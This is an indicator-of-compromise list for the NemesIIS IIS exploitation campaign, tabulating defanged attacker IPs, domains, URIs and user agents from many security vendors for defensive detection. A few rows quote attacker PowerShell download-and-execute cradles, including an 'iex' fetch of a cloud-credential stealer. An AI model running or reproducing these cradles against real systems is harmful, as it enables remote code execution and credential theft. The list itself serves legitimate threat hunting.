# Indicators of compromise: CVE-2026-142748 (NemesIIS)

Indicators are defanged here (`[.]`, `hxxp`). The script uses the refanged values.
Random parts change on every host, so match on the fixed parts.

Sources (links and how each was checked: [SOURCES.md](SOURCES.md)): **MS** = Microsoft MSRC,
**FE** = Field Effect (update 12, 2026-12-16, update 13, 2026-12-22, and "NemesIIS: How the campaign evolved", 2026-12-10, revised 2026-12-15), **R7** = Rapid7 (2026-12-09, updated 2026-12-11), **H** = Huntress blog and
IOC CSV (2026-12-10, update 9 on 2026-12-15; indicator table read again on 2026-12-17), **A** = Acronis TRU (advisory and the "48 hours in" post, 2026-12-10, revised 2026-12-14), **K** = Kaseya (updated 2026-12-11), **AW** = Arctic Wolf (own telemetry and malware analysis, 2026-12-09, updated 2026-12-11, and 2026-12-17 with the NemMod backdoor),
**TS** = TrustedSec, **SO** = Sophos X-Ops IoC CSV (2026-12-10, rows to 2026-12-14), its live blog (update of 2026-12-14 19:59 UTC) the Sophos MDR post on ransomware cases (2026-12-14) and its post "The NemesIIS case that wasn't" (cases of 9 to 17 December), **BD** = Bitdefender IoC CSV (2026-12-10), **SR** = SOCRadar (staging-server write-up, updated 2026-12-12, and a global campaign, 2026-12-12),
**NA** = N-able MDR (first-hand, 2026-12-09, updated 2026-12-11) and N-able Nightscope (one attack chain, 2026-12-17), **MSB** = Microsoft Security blog on ARTEX, the interim workaround and the Autohunt worm (2026-12-11, worm added 2026-12-15), **360** = Qihoo 360 antivirus team (WeChat, about 2026-12-11/12; third-party, not independently verified), **HL** = HoneyLabs honeypot report (first-hand; live timeline, last entry read 2026-12-29 08:46 UTC), **HR** = Hudson Rock (an exposed operator workspace, 2026-12-12), **EL** = Elastic Security Labs (own telemetry, 2026-12-10) and Elastic's detection rules, **LV** = Lupovis (an operator's exposed server, its sensors and more posts, 2026-12-10 to 2026-12-17), **CY** = Cynet (telemetry and investigations, 2026-12-10, updated 2026-12-11), **U42** = Unit 42 (Managed Threat Hunting, updated 2026-12-13), **SY** = Symantec Threat Hunter Team (updated 2026-12-10), **DD** = Datadog Security Labs (own investigations, 2026-12-11), **DT** = Darktrace (updated 2026-12-14), **BL** = Blumira (2026-12-10), **HF** = HarfangLab (France; customer telemetry, 2026-12-11), **DV** = Divert (an operator's exposed controller, 2026-12-11), **WT** = watchTowr (its IIS honeypots: IOC repository 2026-12-10 and blog 2026-12-12), **IW** = Infrawatch (2026-12-11), **ZN** = Zero Networks (own telemetry, 2026-12-11), **ISC** = SANS Internet Storm Center (diary 33602, 2026-12-10), **WS** = WithSecure (own EDR telemetry and incident response, 2026-12-11), **ES** = eSentire (own cases, 2026-12-10, and advisory, 2026-12-09), **ET** = ESET Research (worm analysis, 2026-12-14), **JP** = JPCERT/CC (own investigation, 2026-12-14), **LB** = LevelBlue SpiderLabs (2026-12-09, indicators updated 2026-12-10), **TD** = ThreatDown (own EDR and MDR cases, 2026-12-14), **ZS** = Zscaler (2026-12-09), **WZ** = Wiz (Sensor post, 2026-12-11), **BZ** = Beazley Security Labs (advisory BSL-A1259, worm analysis of 2026-12-14), **FC** = Firestorm Cyber (one incident it handled, 2026-12-16), **DF** = Defensium (own telemetry, 2026-12-11), **RL** = ReversingLabs (sample analysis, 2026-12-15, 24,657 compiled exploit pages, 2026-12-18, and the NukeRAT notebook with its IOC files, 2026-12-23), **GZ** = Guardz (one incident, 2026-12-11, "IIS Armageddon", 2026-12-16, and echo-marker probes on 13 hosts, 2026-12-27, updated 2026-12-28), **SQ** = SecurityHQ (one incident, 2026-12-11, updated 2026-12-14), **FG** = Fortgale (Italy; own MDR case and sample analysis, 2026-12-14, updated 2026-12-15), **S1** = SentinelOne (what it saw on compromised servers, 2026-12-18), **TR** = Threatray (malware analysis, 2026-12-11), **OS** = OffSec (its IIS honeypot, 2026-12-16), **RQ** = ReliaQuest (its own investigations, 2026-12-10), **RD** = a community post on Reddit r/threatintel (2026-12-14; not independently verified; its new hosts cited by public urlscan.io scans), **MO** = a security researcher's abuse report to MoneroOcean (GitHub issue, 2026-12-12), **FI** = NCSC-FI (Traficom) warning 2026-2, **SE** = Seqrite (Sorry ransomware cases it triaged, 2026-12-21), **TL** = ThreatLocker (Millenium RAT chain from its MDR cases, 2026-12-22, and its exploitation guide), **FS** = Forescout Vedere Labs (an attacker's open directories, 2026-12-21), **DA** = Soroush Dalili (lab research on the exploit and on key rotation, 2026-12-23), **TP** = Thomas Patzke's lab reproduction of the exploit (SigmaHQ PR #6866), **SG** = SigmaHQ rules, **SP** = Splunk Security Content, **MS22** = Microsoft Security blog posts on IIS modules (2022-07-26, 2022-12-12). Community detection packs on GitHub (read 2026-12-13; not vendor sources, see [SOURCES.md](SOURCES.md#community-detection-packs)): **UB** = ubais7, **SA** = Salehswt, **TN** = Tenrion618, **MB** = merabytes. FE also cites Sophos, Blackpoint Cyber and other researchers.

## How indicators are classified

1. **Vendor-validated** - IPs, domains, hashes, file/task/registry artifacts and command-line
   patterns from a first-hand vendor that observed or reproduced the activity. These fill the
   tables below; every row names its source.
2. **Community-observed** - behaviour widely reported but not independently validated, used only as
   low-confidence context. The scanner User-Agents in NEM-HTTP-007 are the clearest example; the PoC markers from community detection packs (UB, TN) are another. The post on Reddit's r/threatintel (RD) is the one community source of hosts: they are in the tables below, marked RD, cited by public urlscan.io scans, and match like vendor values.
3. **Engineering heuristics** - the behavioural rules (`NEM-HTTP-*`, `NEM-CORR-*`), built from the
   structure of the observed exploitation rather than from a vendor signature. They look for
   combinations of request features and never assert successful execution. See
   [Behavioural detection rules](#behavioural-detection-rules-engineering-heuristics).

## Network

| Indicator | Type | Context | Source |
|---|---|---|---|
| 38.107.226[.]234, 23.166.88[.]228, 68.168.29[.]23, 67.220.72[.]79 (corrected by R7 on 2026-12-11; was 67.220.7[.]79), 23.166.88[.]28, 38.114.120[.]119, 38.91.106[.]108, 38.75.137[.]171, 68.168.29[.]21, 23.166.88[.]129, 169.197.142[.]15, 67.220.73[.]34, 38.143.66[.]60, 67.220.85[.]202, 68.164.5[.]119, 38.91.107[.]112 | IP | Exploitation source IPs | R7 |
| 91.224.92[.]155, 211.167.49[.]15, 104.248.167[.]239, 64.227.29[.]56 | IP | Exploitation source IPs added in Rapid7's 2026-12-11 update | R7 |
| 2.59.219[.]38, 23.95.190[.]126, 38.55.133[.]238, 38.60.235[.]144, 45.82.101[.]9, 46.36.35[.]71, 64.83.17[.]253, 64.120.92[.]37, 70.34.206[.]199, 84.32.70[.]155, 92.44.163[.]16, 103.142.212[.]35, 103.163.66[.]187, 117.238.234[.]161, 124.222.21[.]29, 130.12.182[.]25, 132.243.175[.]146, 140.235.39[.]236, 144.208.127[.]163, 146.70.147[.]23, 149.104.31[.]205, 149.104.83[.]63, 149.248.17[.]88, 151.243.18[.]14, 153.126.164[.]182, 162.35.108[.]23, 167.172.148[.]209, 177.231.251[.]14, 185.194.53[.]220, 198.104.107[.]142, 200.125.32[.]102, 206.238.180[.]72, 208.123.119[.]125 | IP | Payload and staging hosts that Sophos lists as "From Sophos telemetry" (downloads of `.exe`, `.dll`, `.ps1`, web shells, tunnelling tools after exploitation; ports vary) | SO |
| 38.33.137[.]145, 38.33.137[.]163, 38.33.129[.]162, 38.33.135[.]99, 212.83.162[.]37, 104.223.123[.]137, 154.66.106[.]155, 91.92.43[.]233, 149.71.98[.]81, 177.72.161[.]228 | IP | Bitdefender telemetry: stager and beacon hosts (the `38.33.129[.]162` and `38.33.135[.]99` hosts also on SQL Servers without IIS), payload hosts for the `nvm.exe` dropper, the `file.exe` loader and `svchost.exe` implants, a scanner source and a hands-on follow-on source | BD |
| 87.118.88[.]159:8000, 132.243.166[.]7 | IP | Bitdefender telemetry, rows from 2026-12-10/11: payload host for the Chrome-1 miner loader (certutil download) and payload host for `VMware.exe` (saved as `v.exe`) | BD |
| 193.239.166[.]54:81, 194.36.178[.]241 | IP | C2 of `nms_stage.exe` (ftp `upsupx3.txt`, `/ip`, `/report`), rows in the Huntress CSV added after 2026-12-11 | H |
| neme.excellentboy[.]xyz, exoticamart.oss-ap-southeast-1.aliyuncs[.]com | Domain | Payload host for `nemesiis.exe` and `msedge_http.dll` (also in the Sophos telemetry CSV); attacker-created Alibaba OSS bucket for `ml.ps1` payloads. Block the bucket, not the provider | BD, SO |
| 103.96.1[.]40, 103.96.1[.]50 | IP | Initial access to a Weaxor ransomware victim (first probe 2026-12-09 15:27). ThreatDown saw 103.96.1[.]40 itself: the first file was encrypted 57 seconds after its connection | 360, TD |
| 157.254.222[.]237, 95.137.214[.]89 | IP | Source of the `X-Cmd` PoC variant in a Sorry ransomware case (2026-12-11 00:17); 95.137.214[.]89 is listed without a role in the summary used | 360 |
| 111.55.75[.]72, 47.94.191[.]186, 47.76.167[.]113 | IP | Scanners on shared or dynamic ranges (mobile carrier, cloud provider): `X-Marker` check-mode PoC (2026-12-11 01:02) and `NEMESIIS-RCE` mass scan (02:07). **Low confidence, expiry 2027-01-10; on their own they report Medium / Low. Not for permanent blocking** | 360 |
| 45.67.86[.]85 (serves `client_console.exe`), 77.239.124[.]139 (ports 6488 and 6477; `/v1/bootstrap`, `/heartbeat`, `/log`, `/daemon`, `/config`, `/agent`), 23.148.180[.]192:19199 (`/updates/check`) | IP | Payload and C2 hosts, 2026-12-11/12: `client_console.exe` saved in `C:\windows\temp` and started; a PowerShell agent loader, which ThreatLocker saw install XMRig and the Millenium RAT; the agent's C2 (AES-CBC and HMAC-SHA256, check-in every 10 seconds) | HL, TL |
| 217[.]154[.]63[.]180, 159[.]223[.]213[.]65, 87[.]83[.]64[.]13, 107[.]172[.]10[.]154, 189[.]24[.]66[.]66, 202[.]79[.]161[.]61, 68[.]64[.]181[.]203, 156[.]67[.]218[.]37, 38[.]60[.]125[.]177, 180[.]210[.]220[.]54 | IP | Exploit senders that ran commands or dropped files afterwards (2026-12-09 to 12): a certutil download of a miner, a PowerShell loader, the `WebGrease.Ext.dll` module, `PotatoRun.exe`, recon commands | HL |
| 167[.]86[.]122[.]185, 54[.]46[.]68[.]6, 8[.]218[.]234[.]140, 23[.]81[.]40[.]18, 49[.]51[.]252[.]22, 125[.]115[.]119[.]160, 31[.]40[.]205[.]155, 104[.]248[.]198[.]37, 68[.]183[.]10[.]174, 188[.]166[.]103[.]124, 85[.]155[.]15[.]124, 178[.]128[.]246[.]176, 188[.]166[.]86[.]210, 87[.]98[.]227[.]134, 167[.]71[.]76[.]59, 152[.]42[.]129[.]76, 164[.]90[.]193[.]86, 167[.]71[.]73[.]75, 178[.]128[.]246[.]40, 164[.]90[.]203[.]159, 104[.]248[.]82[.]37, 134[.]122[.]55[.]196, 159[.]65[.]205[.]31, 167[.]71[.]2[.]78, 68[.]183[.]14[.]6, 142[.]93[.]230[.]107, 159[.]223[.]214[.]172, 159[.]223[.]219[.]212, 188[.]166[.]109[.]9, 34[.]101[.]232[.]26, 34[.]105[.]195[.]128, 34[.]107[.]97[.]40, 34[.]12[.]146[.]108, 34[.]128[.]104[.]90, 34[.]128[.]76[.]186, 34[.]14[.]192[.]89, 34[.]146[.]251[.]112, 34[.]147[.]230[.]113, 34[.]150[.]53[.]32, 34[.]153[.]185[.]3, 34[.]180[.]127[.]171, 34[.]84[.]110[.]70, 34[.]84[.]178[.]251, 34[.]84[.]236[.]85, 34[.]87[.]221[.]122, 34[.]92[.]109[.]73, 34[.]92[.]117[.]25, 34[.]92[.]187[.]244, 34[.]92[.]77[.]26, 34[.]93[.]254[.]86, 35[.]197[.]168[.]49, 35[.]200[.]45[.]59, 35[.]204[.]214[.]57, 35[.]229[.]144[.]230, 35[.]241[.]105[.]140, 35[.]243[.]124[.]230, 182[.]134[.]26[.]223 | IP | Exploit senders that only sent marker or validation checks (2026-12-09 to 12), mostly DigitalOcean and Google Cloud. **Low confidence, expiry 2027-01-10; on their own they report Medium / Low. Not for permanent blocking** | HL |
| aic2.fuckapt[.]com | Domain | Dropper host: `/nim142748/check_in?os=windows&arch=amd64` and `/gorstatic/x9k`, fetched with an `X-Implant-Token` header | HL |
| mine.c3pool[.]com, pool.supportxmr[.]com | Domain | Monero pools of the XMRig 6.27.0 dropped as `C:\Windows\Temp\svchost.exe` (TLS; wallet in the command-line table) | HL |
| files.catbox[.]moe | Domain | Public file host; `coa1bx.dll` (the XMRig) fetched with certutil. Alone Medium / Low, like `filebin.net` | HL |
| 64[.]204[.]80[.]111, 144[.]76[.]60[.]58, 221[.]121[.]2[.]177, 94[.]183[.]156[.]20, 89[.]39[.]66[.]235, 81[.]22[.]193[.]248, 185[.]23[.]253[.]98, 217[.]138[.]201[.]140, 9[.]247[.]136[.]111, 45[.]61[.]129[.]114, 198[.]200[.]58[.]21, 158[.]247[.]202[.]78, 203[.]91[.]76[.]102, 183[.]82[.]123[.]79, 51[.]15[.]109[.]222, 8[.]221[.]108[.]61, 59[.]110[.]156[.]10, 204[.]12[.]163[.]85, 201[.]235[.]66[.]22, 111[.]124[.]198[.]113, 103[.]40[.]14[.]87, 171[.]232[.]252[.]238, 120[.]199[.]9[.]131, 110[.]42[.]32[.]117, 47[.]79[.]86[.]207, 111[.]170[.]153[.]149, 8[.]138[.]87[.]19, 43[.]226[.]58[.]240, 94[.]103[.]168[.]97, 222[.]138[.]96[.]137, 36[.]154[.]76[.]210, 31[.]24[.]80[.]50, 117[.]187[.]184[.]207, 116[.]62[.]4[.]149, 58[.]87[.]96[.]44, 114[.]66[.]36[.]40, 43[.]163[.]227[.]71, 152[.]233[.]30[.]18, 103[.]88[.]33[.]101, 185[.]229[.]190[.]98, 144[.]52[.]87[.]41, 82[.]156[.]215[.]91, 180[.]188[.]16[.]105, 51[.]75[.]116[.]50, 156[.]234[.]168[.]2, 144[.]52[.]87[.]11, 155[.]117[.]98[.]101, 104[.]233[.]151[.]35, 68[.]221[.]224[.]102, 198[.]38[.]83[.]6, 191[.]101[.]130[.]216, 102[.]220[.]160[.]82, 77[.]74[.]96[.]2, 146[.]4[.]7[.]30, 188[.]166[.]25[.]149, 136[.]244[.]112[.]248, 103[.]121[.]91[.]75, 149[.]104[.]78[.]225, 83[.]96[.]72[.]1, 188[.]190[.]31[.]57, 172[.]105[.]169[.]125, 196[.]206[.]225[.]68, 196[.]206[.]225[.]70, 185[.]211[.]100[.]226, 105[.]66[.]133[.]67, 42[.]61[.]41[.]5, 106[.]51[.]68[.]70, 72[.]2[.]1[.]24, 91[.]231[.]186[.]50, 159[.]65[.]135[.]219, 189[.]105[.]65[.]64, 210[.]1[.]226[.]5, 66[.]154[.]101[.]49, 47[.]243[.]64[.]18, 177[.]11[.]55[.]112, 38[.]98[.]2[.]33, 38[.]98[.]2[.]44, 67[.]205[.]0[.]146, 170[.]39[.]193[.]185, 176[.]52[.]129[.]69, 111[.]93[.]127[.]58, 120[.]29[.]5[.]1, 189[.]172[.]26[.]35, 181[.]193[.]33[.]234, 64[.]89[.]161[.]7 | IP | Sophos telemetry, rows the CSV gained after 2026-12-10: payload and staging hosts (downloads of `.exe`, `.ps1`, web shells, tunnelling tools; ports vary), read from the original CSV on 2026-12-11 | SO |
| 198.211.100[.]122 (ports 80, 8000, 8080) | IP | Staging and payload server that SOCRadar examined (privilege-escalation tools, web shell dropper) | SR |
| 3024601841 (decimal form of 180.71.194[.]241), port 1999, path `/c` | Command line | `iWR -USEb hxxp://3024601841:1999/c\|ieX` run through `cmd /c start /b powershell`; the dotted address does not match a search | FE (update 8) |
| 23.166.88[.]6 | IP | Exploit source, in-process probe that adds an `X-Marker` response header (2026-12-09 08:56 UTC) | FE |
| 38.33.137[.]165 (ports 21053, 30858) | IP | Cobalt Strike C2 / loader host | R7 |
| 149.104.111[.]71 | IP | Variant D loader (`/x`, `/nw.exe`, `/hit`) | FE, RQ, TL |
| 179.43.175[.]22, 179.43.175.22.nip[.]io | IP / domain | Variant E (`avkiller_2d.zip`, `v8agent.exe`) | FE |
| 45.248.9[.]172:8518 | IP | `cve.exe` download | FE |
| 45.86.68[.]64 | IP | `1.ps1` in-memory loader | FE, RQ |
| 132.243.175[.]158:8008 | IP | Payload source: a Nim agent (`FinalNimAgent.exe`, run as `iis2.exe`) | WS, ES, FE (Sophos), S1 |
| 129.226.91[.]205:8081 | IP | PowerShell reverse shell on a domain controller | H |
| 38.102.85[.]181 | IP | Invoke-ConPtyShell host | H |
| 45.39.198[.]18, c05.45-39-198-18.sslip[.]io | IP / domain | `install.ps1` miner loader (`:8081`) / C2 | SO, WS, FE (researchers) |
| filebin[.]net/nemesiis2026/ | URL | Script staging | FE |
| 888317[.]xyz | Domain | TDGate C2 | FE (Blackpoint) |
| td-pool-01.f1push-eino.workers[.]dev | Domain | TDGate config | FE |
| gulf.moneroocean[.]stream:443 | Domain | Mining pool | FE |
| kaquanhao.oss-cn-hongkong[.]aliyuncs[.]com | Domain | NukeRAT download | FE (researchers) |
| `/Swagger/Display/ver2/v9.26/cloud/2A8GE`, `/Swagger/Define/ver2/v4.01/cloud/XLNZ7` | URI | Cobalt Strike GET/POST | R7 |
| `Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6` | User-Agent | Cobalt Strike beacon | R7 |
| 180.71.194[.]241:4999, :5999 (`/s`), :6999 | IP | Miner installer script; `b.bat` and payload delivery on ports 5999 and 6999 (GZ) | H, K, AW, GZ |
| 134.255.225[.]217:8082 | IP | `netsrv.exe`, `tesst.json` miner config | H, AW |
| 38.242.137[.]130:7000 | IP | `netsrv.exe` download, miner pool | H, A |
| 104.243.43[.]115:443 | IP | Private mining pool | H |
| 149.56.17[.]168:8384 | IP | `Administrator_svc.ps1`, `recovery-stage.ps1`, `EfsRuntime.cs.gz` | H |
| 59.96.60[.]100:6767 (`/f`) | IP | Batch script `f` (miner install) | H |
| 95.179.136[.]140:8443 | IP | Cobalt Strike command server | A |
| 144.31.6[.]10:7444, :443 | IP | PowerShell reverse shell controller | A |
| 130.94.109[.]54 (`/x.ps1`) | IP | PowerShell download cradle, saved as `C:\Windows\Temp\b.dat` | A |
| 182.255.88[.]100 (`/install-1.bat`) | IP | Batch download with certutil | A |
| 2.57.122[.]129:9099 (`/inst<digits>.hta`) | IP | HTA payload run by `mshta.exe` | A |
| 130.94.92[.]168 (`/test.txt`), 151.2.181[.]218:443 | IP | Miner infrastructure (pool or proxy) | A |
| un.info[.]np | Domain | Hosts an ASPX web shell | H |
| pub-9156483da38d45109355f96a7ae12cc1.r2[.]dev | Domain | `agent-windows.exe` miner agent | H |
| webcast-lou-operating-fellowship.trycloudflare[.]com, friend-longest-interested-clients.trycloudflare[.]com | Domain | Second-wave / new-wave payload delivery | A |
| 64.176.59[.]221, 23.94.252[.]94 | IP | Exploitation sources (IPS logs) | NA |
| 68.164.5[.]179 | IP | Python implant channel: target of 90 repeated connections in one case (NA); two hosts talked to it on port 443 (GZ) | NA, GZ |
| proxy2.plexmex1bcd[.]tech | Domain | Host the embedded Python implant connects to | NA |
| 43.163.227[.]71:443 | IP | HTTP POST beacon sending host details as JSON (already listed from Sophos) | NA, SO |
| 186.240.199[.]73, 69.48.229[.]90:443 (`/main.exe`) | IP | Payload hosts in Elastic's post-exploitation telemetry | EL |
| 149.104.111[.]81 (`/x`, `/x/<hex>`, `/nw2.exe`) | IP | Loader host (also in the Sophos CSV, without a telemetry note) | EL, K |
| 179.43.140[.]215 | IP | Exploit source | A |
| 172.245.80[.]44:443 | IP | C2 of the `nms` cloud-credential stealer | A |
| 141.95.72[.]59:443, 15.235.234[.]199:443 | IP | Hosts of the `netsrv` miner cluster | A |
| 38.76.210[.]37:4434 | IP | WDSEnum C2 | A |
| greedycat.oss-cn-hongkong[.]aliyuncs[.]com | Domain | OSS bucket hosting the WDSEnum side-load. Block the bucket, not the provider | A |
| relay.coral-86.eu[.]org, nemesis-relay.coral-86-2.workers[.]dev, nemesis-relay.infraestrutura-dab.workers[.]dev | Domain | Relays of the `nms` / `nc.ps1` stealer, which takes AWS IAM role and ECS credentials: `iex((iwr -usebasicparsing hxxps://relay.coral-86.eu[.]org/nc.ps1).content)` | A, K, SO |
| openclowrestui[.]com | Domain | Operator panel (`/api/v2`, `POST /api/v2/generator/builds`) | LV |
| localaiphotoshop[.]com, near-copper-alligator.myfilebase[.]com (an IPFS gateway host serving two payload CIDs) | Domain | Hosts in Elastic's indicator list (both also in the Sophos telemetry CSV) | EL, SO |
| docushare.b-cdn[.]net (`/GetDocumentByName.php?path=abc.zip`) | Domain | CDN host serving an archive. Moderate: the name matches a commercial product | EL |
| downlsrv[.]com | Domain | In Kaseya's 2026-12-11 update and the Sophos telemetry CSV. Moderate: Kaseya does not say whether it saw it itself | K, SO |
| 211.167.38[.]218, 211.167.38[.]226 | IP | Exploit sources that sent PowerShell-downloader requests | AW |
| 130.94.37[.]220 | IP | TdAgent stage 1 distribution host | AW |
| 149.104.111[.]81 (`/nw2.exe`, `/hit`, `/x/fa37eeab`, `/xt/`), 167.172.148[.]209 (`/7d7f94ffc8.ps1`) | IP | Already listed; Arctic Wolf saw both itself: the TdAgent loader host, and the server of the second-wave ransomware script | AW |
| 198.211.104[.]54 (`/data.js`) | IP | Sorry ransomware: the encryptor's C2 (H); the payload host, which also sent the exploit (U42) | H, U42, SE |
| 168.144.137[.]247 | IP | Exploit source in a Sorry ransomware intrusion | U42, SE |
| 45.3.54[.]103, 65.111.26[.]133, 79.133.42[.]141, 5.253.57[.]10 | IP | Exploit sources in one victim's IIS log: the first vulnerability test, six failed shell commands, `whoami` read back by a second operator, and machine-key retrieval by a third | A |
| 89.180.86[.]231:8085 (`/get/4YPrxw6WQL/netsrv.exe`) | IP | `netsrv.exe` payload host | SY |
| 107.189.10[.]95 | IP | "Secondary IP" in Symantec's NemesIIS Beacon cluster (role not given: Moderate) | SY |
| 134.122.137[.]20, 137.220.133[.]186 | IP | Sent the `stub_inproc.exe` in-memory loader (`X-P` and `X-S` headers) | HL |
| 137.220.129[.]21:52905, 137.220.137[.]164:57091 | IP | Reverse-HTTP stager hosts the loader called | HL |
| 95.135.181[.]100, 165.154.207[.]121, 172.245.30[.]53, 146.70.117[.]56, 135.148.169[.]50, 150.241.246[.]7, 178.128.255[.]38 | IP | Exploit sources that ran code: a cloud-key hunt, a `web.config` read, the `default_ojps.ashx` web shell, commands through `X-C0` / `X-O` headers, an S3 download and `_useLegacyPathHandling`, a catbox download, a marker check under `/owa/` | HL |
| alphaprod.s3.amazonaws[.]com | Domain | Attacker S3 bucket serving `Chrome-2.exe` and `lake`. Block the bucket, not the provider | HL |
| 146.19.49[.]222 | IP | Sent only an `X-Marker` probe, answered 404 (Low, with an expiry date) | FE |
| 178.128.254[.]135, 188.166.115[.]134, 178.62.241[.]102, 188.166.49[.]40, 68.183.1[.]199, 142.93.137[.]231, 167.99.218[.]171, 159.223.237[.]211 | IP | Cloud hosts that only sent the exploit check (Low, with an expiry date) | HL |
| 179.236.99[.]85, 143.244.55[.]162 | IP | Exploit sources that ran commands; the first downloaded `hxxps://28ky[.]co/ins.txt` to `%TEMP%\int.ps1` and ran it | HL |
| 28ky[.]co | Domain | Serves `ins.txt` | HL |
| 206.119.184[.]30, 208.87.206[.]121:57289 (`/Swagger/DoFor/ver2/v1.86/cloud/NIX352Y`) | IP | Sent the `stub_inproc.exe` in-memory loader; the reverse-HTTP stager host it called | HL |
| 58.151.88[.]135, 104.248.205[.]91, 206.189.14[.]15 | IP | Hosts that only sent the exploit check (58.151.88[.]135 also an IIS2Bleed request) (Low, with an expiry date) | HL |
| 143.198.171[.]155 (`/hello.png`), 64.225.113[.]131 | IP | Sorry ransomware loader: exploit sources (LV, SE); the first also serves the `hello.png` .NET payload, and is the C2 built into the Variant A encryptor (SE) | LV, SE |
| 176.65.149[.]159, 176.65.148[.]91 | IP | Ran the `nc.ps1` cloud-credential stealer through the `X-C` header | LV |
| 45.138.12[.]45 | IP | The Nxploited operator: web shell attempts, then secrets read one by one | LV |
| 198.13.159[.]41, 20.127.97[.]15 | IP | SharePoint machine-key stealer; `cmd.exe /c whoami` through the exploit | LV |
| 51.79.162[.]49, 167.104.103[.]8 | IP | The pentest crew's exfiltration server (HTTP PUT); another crew's upload host, found in a script on a victim | LV |
| 107.149.188[.]45 | IP | Direct TCP C2 of the Go implant (`1.exe`, `windows-check-tools.exe`) | DD |
| 113.20.3[.]196 | IP | C2 of the MinerMonitor Node.js agent (`install-1.bat`) | DD |
| 196.251.102[.]210 | IP | Metasploit and XMRig host, Meterpreter C2 | DD |
| recorde.nameresolve[.]online | Domain | C2 that the EtherHiding implant reads from a Polygon smart contract | DD |
| ssl.aaaaaaaa[.]cyou | Domain | DNS lookup while `jer1.exe` installed an NSSM miner (Moderate) | DD |
| 48.102.239[.]2 | IP | First code execution in one incident, then a PowerShell download attempt (Moderate); Darktrace and Divert list it too, without a role | FC, DT |
| 92.51.2[.]85:8181 | IP | PowerShell payload host | BL |
| 51.146.240[.]30 (`/vmware.exe`) | IP | Serves the hcons-agent launcher | HF |
| www.ll0c[.]top | Domain | C2 of the `cve.exe` / `dllhostx.exe` implant | HF |
| c05.143-246-58-21.sslip[.]io | Domain | XMRig mining pool (listed by its exact name) | HF |
| authshieldmax[.]com | Domain | Telemetry, task and payload service of a Notepad++ plugin agent found on an operator's server | DV |
| kargotakibi[.]org (`/keyy.txt`) | Domain | Served `keyy.txt` (urlscan.io scan, 2026-12-13), the web shell that a PowerShell dropper saves as `defauIt.aspx` in a writable folder of the web root. The site itself is a Turkish parcel-tracking site | RD |
| 59281edf.gosite-exo-hu.pages[.]dev (`/l4.ps1`) | Domain | Served `l4.ps1` (urlscan.io scan, 2026-12-14), which a PowerShell loader runs in memory; miner files then appear in `C:\Windows\Temp`. Listed by its exact name: `pages.dev` is Cloudflare Pages | RD |
| 192.163.172[.]224:36351, 193.143.1[.]163 | IP | Ransomware cases: C2 of the stager injected into `notepad.exe` (started with no arguments under the app pool identity); C2 of the Weaxor encryptor | SO |
| 64.178.113[.]197 (`:666/xmrigCCall/jer1.exe`) | IP | Miner payload host (the `jer1.exe` URL row has no note) | SO |
| 208.169.82[.]141:11000 | IP | Sophos telemetry row of 2026-12-14, role not stated (Moderate) | SO |
| 197.255.224[.]29:8384 (`/t/<token>/capability-stage.ps1`) | IP | First stage of a privilege escalation framework, saved as `C:\Windows\Temp\cap.run-<hex>.ps1`; SentinelOne calls it the staging server for machine-key theft and potato tools | WS, SO, S1 |
| 156.246.93[.]111 (`/install.ps1`, ports 8081 and 80; decimal `2633391471`) | IP | `w3wp.exe` started `cmd.exe` and PowerShell, which downloaded and ran `install.ps1`; the Sophos CSV lists the URL as Weaxor | FE, SO |
| 198.46.87[.]192 | IP | Exploit source: an in-process probe, then an `X-C` `whoami` command that endpoint policy blocked; the first source at Field Effect's honeypot sensors (2026-12-10, user agent `Mozilla/5.0 (NemesIIS)`) | FE |
| 160.30.50[.]119, 45.138.12[.]6, 45.138.12[.]48 | IP | Exploit sources: `X-C` command attempts; the Nx-zD operator (Field Effect names the range 45.138.12[.]0/24) (Moderate) | FE |
| 162.243.23[.]150, 167.150.100[.]93, 170.231.239[.]86, 206.189.117[.]150, 176.111.224[.]22, 34.47.245[.]141, 34.84.39[.]66, 168.232.86[.]184, 185.93.68[.]89, 176.120.22[.]147 | IP | Hosts that only probed (2026-12-13/14): an in-process `NEMESIIS-RCE:` probe with an `X-NemesIIS` run token, exploit probing on 13 December, the `X-Marker: PWNED-` probe, a `NEMESIIS-RCE:` checker, a fixed `X-Marker` value with a new user agent on each request (Low, with an expiry date) | FE |
| 64.227.72[.]63, 165.22.200[.]180, 188.166.120[.]117, 178.62.234[.]98, 159.223.230[.]42, 188.166.51[.]155, 178.128.255[.]164, 167.71.66[.]220, 167.99.45[.]48, 178.62.233[.]225, 103.94.227[.]35, 43.133.180[.]96 | IP | nemesiis-go hosts, each used for a single run, "useful for reviewing past logs rather than for blocking" (Low, with an expiry date) | FE |
| 211.43.12[.]103 | IP | Code that sets `X-S: 0186` and starts PowerShell with a request header named `c`: `iwR -UsEB hxxps://crossing-builder-alleged-cornwall.trycloudflare[.]com/f\|iex` | HL |
| crossing-builder-alleged-cornwall.trycloudflare[.]com | Domain | Cloudflare quick tunnel serving that script (also in the Sophos CSV, without a note). Listed by its exact name | HL, SO |
| 144.172.96[.]5, 188.166.8[.]16, 5.189.159[.]37, 218.255.96[.]245 | IP | Exploit sources that ran code (2026-12-13 to 15): ASP.NET machine keys read by reflection (`s_autogenKeys`, later the configured keys); the PowerShell loader for 77.239.124[.]139:6477 (`nemesiis-go`, bearer token `yup`); a sender that ran commands | HL |
| 164.92.153[.]42, 167.99.41[.]116, 206.189.1[.]160, 209.38.110[.]126, 146.190.229[.]28, 178.128.250[.]176, 188.166.104[.]135, 1.164.244[.]241 | IP | Hosts that only sent the exploit check (Low, with an expiry date) | HL |
| 89.40.145[.]75, 54.36.62[.]45 | IP | The NEMGUARD crew: exploit checks, `Chrome-2.exe` installs, the in-memory "close" (`_useLegacyPathHandling` set by reflection) and the guard (`nemesiis-local-guard`); the second address only installed `Chrome-2.exe`. 135.148.169[.]50 (HL) is the crew's other address | LV, HL |
| 52.128.242[.]90:443, 216.118.252[.]34:443 | IP | "Sustained suspicious communications"; "suspected secondary or fallback communication infrastructure" (Moderate) | ZN |
| 187.15.134[.]252, 77.216.191[.]205, 74.208.24[.]179 | IP | Honeypot exploit sources: the first confirmed code execution (`whoami` and a Temp file write, 2026-12-09 about 11:20 UTC); an `X-Cmd` header web shell; a PowerShell second-stage downloader with `nemesiis-py` recon payloads | WT |
